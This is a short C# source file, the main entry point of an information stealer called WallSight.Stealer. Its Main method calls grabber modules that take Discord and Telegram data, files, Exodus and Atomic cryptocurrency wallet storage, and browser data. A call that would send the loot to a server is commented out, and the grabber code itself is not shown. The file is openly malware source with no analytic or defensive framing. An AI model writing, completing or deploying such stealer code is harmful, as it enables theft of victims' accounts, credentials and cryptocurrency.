using WallSight.Stealer.Core;
using WallSight.Stealer.Core.Browsers;
using WallSight.Stealer.Network;

namespace WallSight.Stealer
{
    public class Program
    {
        static void Main(string[] args)
        {
            DiscordGrabber.Extract();
            TelegramGrabber.Extract();
            FileGrabber.Extract();
            CryptoGrabber.Extract("Exodus", @"Exodus\exodus.wallet");
            CryptoGrabber.Extract("Atomic", @"atomic\Local Storage\leveldb");
            BrowserDataProcessor.Execute();
            // await Sender.SendToServer();
            Console.ReadLine();
        }
    }
}
